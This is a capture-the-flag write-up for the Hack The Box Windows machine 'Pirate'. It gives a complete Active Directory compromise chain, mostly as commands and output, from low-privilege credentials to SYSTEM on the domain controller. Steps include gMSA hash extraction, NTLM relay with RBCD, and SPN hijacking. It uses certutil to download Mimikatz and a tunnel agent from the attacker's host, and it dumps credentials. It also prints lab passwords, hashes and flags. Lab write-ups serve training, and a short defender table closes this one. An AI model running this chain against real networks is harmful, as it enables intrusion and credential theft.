# HTB Pirate — Full Writeup

![HTB Badge](https://img.shields.io/badge/HackTheBox-Pirate-green?style=for-the-badge&logo=hackthebox)
![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Windows-blue?style=for-the-badge&logo=windows)
![Category](https://img.shields.io/badge/Category-Active%20Directory-orange?style=for-the-badge)

> **Platform:** [Hack The Box](https://hackthebox.com)  
> **Machine:** Pirate  
> **Difficulty:** Hard  
> **OS:** Windows Server 2019  
> **Category:** Active Directory  

---

## Table of Contents

- [Network Layout](#network-layout)
- [Initial Credentials](#initial-credentials)
- [Step 1 — Setup & Recon](#step-1--setup--recon)
- [Step 2 — Domain Enumeration](#step-2--domain-enumeration)
- [Step 3 — Pre-Windows 2000 Exploit → MS01$](#step-3--pre-windows-2000-exploit--ms01)
- [Step 4 — gMSA Password Extraction](#step-4--gmsa-password-extraction)
- [Step 5 — Pivoting with Ligolo-ng](#step-5--pivoting-with-ligolo-ng)
- [Step 6 — WEB01 Compromise via NTLM Relay + RBCD](#step-6--web01-compromise-via-ntlm-relay--rbcd)
- [Step 7 — User Flag](#step-7--user-flag)
- [Step 8 — Credential Harvesting with Mimikatz](#step-8--credential-harvesting-with-mimikatz)
- [Step 9 — ForceChangePassword → a.white_adm](#step-9--forcechangepassword--awhite_adm)
- [Step 10 — SPN Hijacking → Domain Admin](#step-10--spn-hijacking--domain-admin)
- [Step 11 — Root Flag](#step-11--root-flag)
- [Full Attack Chain](#full-attack-chain)
- [Key Lessons for Defenders](#key-lessons-for-defenders)

---

## Network Layout

| Host | IP | Role |
|------|----|------|
| DC01 | `10.129.244.95` | Domain Controller (externally exposed) |
| WEB01 | `192.168.100.2` | Internal Web Server (reachable via pivot only) |

**Domain:** `pirate.htb`

---

## Initial Credentials

```
Username: pentest
Password: p3nt3st2025!&
```

---

## Step 1 — Setup & Recon

### Fix Clock Skew (Required for Kerberos)

Kerberos authentication fails if your clock differs from the DC by more than 5 minutes.

```bash
sudo ntpdate -u 10.129.244.95
```

### Set Host Resolver

```bash
echo "10.129.244.95   pirate.htb dc01.pirate.htb" >> /etc/hosts
```

### Port Scan

```bash
sudo nmap -Pn -A -sV -sC -p- 10.129.244.95
```

**Key findings:**

| Port | Service | Notes |
|------|---------|-------|
| 53 | DNS | Domain Controller |
| 88 | Kerberos | Active Directory |
| 389 | LDAP | **Signing NOT enforced ⚠️** |
| 445 | SMB | Signing required on DC01 |
| 5985 | WinRM | Remote management |

> ⚠️ **LDAP signing not enforced** opens the door for relay attacks later.

---

## Step 2 — Domain Enumeration

### Validate Credentials

```bash
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&'
```

### Enumerate Users

```bash
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' --users
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' --users | awk '{print $5}' > usr.txt
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' --rid-brute
```

**Users discovered:**

| Username | Notes |
|----------|-------|
| Administrator | Built-in admin |
| a.white_adm | Kerberoastable, Constrained Delegation |
| a.white | Regular user |
| j.sparrow | Regular user |
| pentest | Our initial account |

### Enumerate Shares

```bash
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' --shares
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' -M spider_plus -o SHARE=SYSVOL
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' -M gpp_password
nxc smb 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' -M gpp_autologin
```

> No GPP credentials found. SYSVOL only contained standard GPO files.

### Kerberoasting

```bash
impacket-GetUserSPNs pirate.htb/pentest:'p3nt3st2025!&' -dc-ip 10.129.244.95 -request
```

Got TGS hash for `a.white_adm` (SPN: `ADFS/a.white`, constrained delegation enabled).

```bash
hashcat -a 0 -m 13100 a.white_adm.hash /usr/share/wordlists/rockyou.txt -O
hashcat -a 0 -m 13100 a.white_adm.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

> Hash not crackable — move on.

### AS-REP Roasting

```bash
impacket-GetNPUsers pirate.htb/ -usersfile usr.txt -dc-ip 10.129.244.95 -no-pass
```

> No accounts vulnerable to AS-REP roasting.

### Check Delegations & LAPS

```bash
nxc ldap 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' --find-delegation
nxc ldap 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' -M laps
```

### Resolve Internal Hostnames

```bash
nslookup web01.pirate.htb 10.129.244.95
# Returns: 192.168.100.2 (internal network — not directly reachable)
```

---

## Step 3 — Pre-Windows 2000 Exploit → MS01$

### What is this attack?

Legacy Active Directory domains include a group called **"Pre-Windows 2000 Compatible Access"**. If `Authenticated Users` is a member of this group (a common misconfiguration), any domain user can read hidden attributes of AD objects — including pre-created machine accounts.

These old machine accounts are sometimes created with their password set to the same value as the account name (minus the `$`). Administrators often forget to change these.

### Enumerate Pre-Windows 2000 Computer Accounts

```bash
nxc ldap 10.129.244.95 -u 'pentest' -p 'p3nt3st2025!&' -M pre2k
cat /root/.nxc/modules/pre2k/pirate.htb/precreated_computers.txt
```

**Found:** `MS01$` with default password `ms01`

### Request TGT for MS01$

```bash
impacket-getTGT 'pirate.htb/ms01$:ms01' -dc-ip 10.129.244.95
export KRB5CCNAME=/home/kali/ms01\$.ccache
klist
```

✅ We now have a Kerberos ticket for the `MS01$` machine account.

---

## Step 4 — gMSA Password Extraction

### What is gMSA?

**Group Managed Service Accounts (gMSA)** are special AD accounts with automatically rotating passwords. Only specific principals listed in `msDS-AllowedToRetrieveManagedPassword` can read the password.

`MS01$` has this privilege over two gMSA accounts.

### Extract gMSA NTLM Hashes

```bash
export KRB5CCNAME=/home/kali/ms01\$.ccache
nxc ldap 10.129.244.95 -k --use-kcache -u 'ms01$' --gmsa --kdcHost dc01.pirate.htb
```

**Results:**

| Account | NTLM Hash |
|---------|-----------|
| `gMSA_ADCS_prod$` | `55d78485f8d9b2d2b37628227ebf936a` |
| `gMSA_ADFS_prod$` | `abad63faa669b6a4eddfd46432f7ca6c` |

### Get Shell on DC01

```bash
evil-winrm -i 10.129.244.95 -u 'gMSA_ADCS_prod$' -H '55d78485f8d9b2d2b37628227ebf936a'
```

✅ We have a WinRM shell on the Domain Controller as `gMSA_ADCS_prod$`.

---

## Step 5 — Pivoting with Ligolo-ng

### Why do we need this?

WEB01 (`192.168.100.2`) lives on an internal network and is not directly reachable from our Kali machine. We need to tunnel our traffic through DC01 to reach it.

### Setup on Kali (Attacker Machine)

```bash
# Create TUN interface
sudo ip tuntap add mode tun dev ligolo
sudo ip link set dev ligolo up

# Add route to internal subnet
sudo ip route add 192.168.100.0/24 dev ligolo

# Start Ligolo proxy
./proxy -laddr 0.0.0.0:11601 -selfcert
```

### Deploy Agent on DC01

Start an HTTP server on Kali to serve the agent:

```bash
cd /home/kali/Downloads/pirate_htb
python3 -m http.server 8000
```

On the DC01 WinRM shell:

```powershell
cd C:\Windows\Temp
certutil -urlcache -split -f http://10.10.14.67:8000/agent.exe agent.exe
.\agent.exe -connect 10.10.14.67:11601 -ignore-cert
```

### Activate Tunnel in Ligolo Proxy

```
ligolo-ng » session
? Specify a session: 1 - PIRATE\gMSA_ADCS_prod$@DC01
[Agent: PIRATE\gMSA_ADCS_prod$@DC01] » start
```

### Verify Connectivity

```bash
nmap -Pn -p 80,443,445,5985 192.168.100.2
```

```
PORT     STATE  SERVICE
80/tcp   open   http
445/tcp  open   microsoft-ds   ← SMB signing: FALSE ⚠️
5985/tcp open   wsman
```

✅ WEB01 is now reachable. SMB signing is **disabled** — perfect for relay attacks.

---

## Step 6 — WEB01 Compromise via NTLM Relay + RBCD

### What is NTLM Relay?

When a Windows machine authenticates over SMB, it sends an NTLM authentication blob. If SMB signing is disabled, an attacker can intercept this blob and replay it against another service — in this case, the DC's LDAP service.

### What is RBCD?

**Resource-Based Constrained Delegation (RBCD)** is a Kerberos feature that allows one computer account to impersonate any user on another. By writing our controlled account into WEB01's delegation attribute, we can later generate tickets as Administrator.

### Attack Steps

**Terminal 1 — Start NTLM Relay targeting DC01 LDAPS:**

```bash
impacket-ntlmrelayx -t ldaps://dc01.pirate.htb --remove-mic --delegate-access -smb2support
```

**Terminal 2 — Coerce WEB01 to authenticate to us:**

```bash
nxc smb 192.168.100.2 -u 'pentest' -p 'p3nt3st2025!&' -M coerce_plus -o LISTENER=10.10.14.67
```

**Relay output (success):**

```
[*] Authenticating connection from PIRATE/WEB01$@10.129.244.95 against ldaps://dc01.pirate.htb SUCCEED
[*] Adding new computer with username: VAEQWFTC$ and password: quWgCI@jSdJ:7M-
[*] VAEQWFTC$ can now impersonate users on WEB01$ via S4U2Proxy
```

**Get Administrator service ticket for WEB01:**

```bash
impacket-getST \
  -spn 'cifs/web01.pirate.htb' \
  -impersonate Administrator \
  'pirate.htb/VAEQWFTC$:quWgCI@jSdJ:7M-' \
  -dc-ip 10.129.244.95
```

**Get SYSTEM shell on WEB01:**

```bash
export KRB5CCNAME=Administrator@cifs_web01.pirate.htb@PIRATE.HTB.ccache
impacket-psexec -k -no-pass web01.pirate.htb -dc-ip 10.129.244.95
```

```
Microsoft Windows [Version 10.0.17763.8385]
C:\WINDOWS\system32> whoami
nt authority\system
```

✅ SYSTEM on WEB01!

---

## Step 7 — User Flag

```powershell
type C:\Users\a.white\Desktop\user.txt
```

```
fb118feae144caff9458bce9acf23cae
```

🚩 **User flag captured!**

---

## Step 8 — Credential Harvesting with Mimikatz

### Download and Run Mimikatz

```powershell
cd C:\Windows\Temp
certutil -urlcache -split -f http://10.10.14.67:8000/x64/mimikatz.exe mimikatz.exe
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

### Key Credential Found

```
User Name : a.white
Domain    : PIRATE
NTLM      : d2593a013aaf8e077ab0e69f9471b4c1
```

---

## Step 9 — ForceChangePassword → a.white_adm

### What is ForceChangePassword?

An Active Directory permission that allows one user to reset another user's password **without knowing the current password**. BloodHound analysis reveals `a.white` holds this right over `a.white_adm`.

### Get TGT for a.white

```bash
sudo ntpdate -u 10.129.244.95
impacket-getTGT pirate.htb/a.white -hashes :d2593a013aaf8e077ab0e69f9471b4c1 -dc-ip 10.129.244.95
export KRB5CCNAME=/home/kali/Downloads/pirate_htb/a.white.ccache
```

### Force Password Reset on a.white_adm

```bash
bloodyAD -u 'a.white' -d pirate.htb --host 10.129.244.95 \
  -p ':d2593a013aaf8e077ab0e69f9471b4c1' \
  set password a.white_adm 'Hacked123!'
```

### Verify Access

```bash
nxc smb 10.129.244.95 -u 'a.white_adm' -p 'Hacked123!'
# [+] pirate.htb\a.white_adm:Hacked123!
```

✅ `a.white_adm` account is now under our control!

---

## Step 10 — SPN Hijacking → Domain Admin

### Understanding the Attack

`a.white_adm` has two key privileges:
1. **Constrained Delegation** to `HTTP/WEB01.pirate.htb` — can impersonate any user to that service
2. **WriteSPN** over `DC01$` — can write Service Principal Names to the DC object

**The trick:** Move the SPN `HTTP/WEB01.pirate.htb` from `WEB01$` onto `DC01$`. Now when we request a ticket impersonating Administrator for that SPN, the DC issues a ticket encrypted with **DC01's long-term key** — making it valid for accessing DC01 itself.

### Get TGT for a.white_adm

```bash
impacket-getTGT pirate.htb/a.white_adm:'Hacked123!' -dc-ip 10.129.244.95
export KRB5CCNAME=/home/kali/Downloads/pirate_htb/a.white_adm.ccache
```

### Find Where the SPN Currently Lives

```bash
nxc ldap 10.129.244.95 -u 'a.white_adm' -p 'Hacked123!' \
  --query "(servicePrincipalName=HTTP/WEB01.pirate.htb)" \
  "sAMAccountName servicePrincipalName"
```

> SPN is on `WEB01$` — we need to move it to `DC01$`.

### Remove SPN from WEB01$

```python
python3 -c "
from ldap3 import Server, Connection, MODIFY_DELETE, ALL
s = Server('10.129.244.95', get_info=ALL)
c = Connection(s, user='pirate\\\\a.white_adm', password='Hacked123!')
c.bind()
c.modify(
    'CN=WEB01,CN=Computers,DC=pirate,DC=htb',
    {'servicePrincipalName': [(MODIFY_DELETE, ['HTTP/WEB01.pirate.htb'])]}
)
print(c.result)
"
# {'result': 0, 'description': 'success'}
```

### Add SPN to DC01$

```python
python3 -c "
from ldap3 import Server, Connection, MODIFY_ADD, ALL
s = Server('10.129.244.95', get_info=ALL)
c = Connection(s, user='pirate\\\\a.white_adm', password='Hacked123!')
c.bind()
c.modify(
    'CN=DC01,OU=Domain Controllers,DC=pirate,DC=htb',
    {'servicePrincipalName': [(MODIFY_ADD, ['HTTP/WEB01.pirate.htb'])]}
)
print(c.result)
"
# {'result': 0, 'description': 'success'}
```

### Abuse Constrained Delegation — Get Administrator Ticket

```bash
impacket-getST \
  -spn 'HTTP/WEB01.pirate.htb' \
  -altservice 'CIFS/DC01.pirate.htb' \
  -impersonate Administrator \
  'pirate.htb/a.white_adm:Hacked123!' \
  -dc-ip 10.129.244.95
```

```
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Changing service from HTTP/WEB01.pirate.htb to CIFS/DC01.pirate.htb
[*] Saving ticket in Administrator@CIFS_DC01.pirate.htb@PIRATE.HTB.ccache
```

### Get SYSTEM Shell on DC01

```bash
export KRB5CCNAME=Administrator@CIFS_DC01.pirate.htb@PIRATE.HTB.ccache
impacket-psexec -k -no-pass dc01.pirate.htb -dc-ip 10.129.244.95
```

```
Microsoft Windows [Version 10.0.17763.8385]
C:\Windows\system32> whoami
nt authority\system
```

✅ SYSTEM on the Domain Controller!

---

## Step 11 — Root Flag

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

```
7251b926905dcae02af5a104048a7454
```

🚩 **Root flag captured! Machine pwned!**

---

## Full Attack Chain

```
pentest:p3nt3st2025!&  (initial creds)
         │
         ▼
Pre-Windows 2000 Exploit
nxc ldap -M pre2k
         │
         ▼
MS01$ TGT  (password = ms01)
impacket-getTGT pirate.htb/ms01$:ms01
         │
         ▼
gMSA Password Extraction
nxc ldap --gmsa → gMSA_ADCS_prod$ NTLM hash
         │
         ▼
Shell on DC01 (evil-winrm)
         │
         ▼
Ligolo-ng Pivot → WEB01 (192.168.100.2) reachable
         │
         ▼
NTLM Relay + RBCD (SMB signing disabled on WEB01)
ntlmrelayx + coerce_plus → VAEQWFTC$ computer account
         │
         ▼
S4U2Proxy → SYSTEM on WEB01
         │
         ▼
[🚩 USER FLAG] C:\Users\a.white\Desktop\user.txt
         │
         ▼
Mimikatz → a.white NTLM: d2593a013aaf8e077ab0e69f9471b4c1
         │
         ▼
ForceChangePassword (a.white → a.white_adm)
bloodyAD set password a.white_adm 'Hacked123!'
         │
         ▼
WriteSPN Abuse → SPN Hijack on DC01$
Move HTTP/WEB01.pirate.htb from WEB01$ to DC01$
         │
         ▼
Constrained Delegation + Protocol Transition
getST -altservice CIFS/DC01.pirate.htb
         │
         ▼
SYSTEM on DC01 (psexec)
         │
         ▼
[🚩 ROOT FLAG] C:\Users\Administrator\Desktop\root.txt
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning |
| `netexec (nxc)` | SMB/LDAP/WinRM enumeration |
| `impacket` | Kerberos attacks, secret dumping, relay |
| `evil-winrm` | WinRM shell |
| `ligolo-ng` | Network pivoting |
| `bloodyAD` | LDAP attribute manipulation |
| `ldap3` | Direct LDAP modification |
| `mimikatz` | Credential harvesting |
| `hashcat` | Password cracking |
| `certipy-ad` | ADCS enumeration |

---

## Key Lessons for Defenders

| Misconfiguration | Fix |
|-----------------|-----|
| Pre-Windows 2000 Compatible Access group contains Authenticated Users | Remove Authenticated Users from this group |
| Machine account password = account name | Audit and rotate pre-created computer account passwords |
| LDAP signing not enforced | Enable LDAP signing and channel binding in Group Policy |
| SMB signing disabled on member servers | Enforce SMB signing domain-wide via GPO |
| gMSA readable by over-privileged accounts | Audit `msDS-AllowedToRetrieveManagedPassword` ACLs |
| ForceChangePassword delegations | Review and remove unnecessary password reset rights in BloodHound |
| WriteSPN on DC objects | Restrict SPN write permissions to Domain Admins only |
| Constrained delegation with Protocol Transition | Avoid using `TrustedToAuthForDelegation` where possible |

---

## References

- [Pre-Windows 2000 Compatible Access Abuse](https://www.thehacker.recipes/ad/movement/kerberos/pre-win2000-compat)
- [gMSA Password Retrieval](https://www.thehacker.recipes/ad/movement/dacl/read-gmsa-password)
- [NTLM Relay Attacks](https://www.thehacker.recipes/ad/movement/ntlm/relay)
- [Resource-Based Constrained Delegation](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd)
- [SPN Jacking](https://www.secureauth.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [Constrained Delegation Abuse](https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained)

---

*Writeup by: [Your Name/Handle]*  
*Date: June 2026*  
*Machine retired — flags are public*
